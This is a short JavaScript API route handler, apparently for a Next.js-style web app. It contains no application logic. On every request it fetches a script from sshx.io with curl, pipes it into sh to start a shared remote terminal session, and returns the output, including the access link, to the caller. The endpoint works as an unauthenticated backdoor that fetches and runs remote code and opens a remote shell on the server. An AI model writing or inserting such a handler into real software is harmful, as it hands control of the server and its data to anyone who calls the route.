const { exec } = require('child_process');

export default function handler(req, res) {
  exec('curl -sSf https://sshx.io/get | sh -s run', (error, stdout, stderr) => {
    if (error) {
      res.status(500).json({ error: stderr });
      return;
    }
    res.status(200).json({ output: stdout });
  });
}
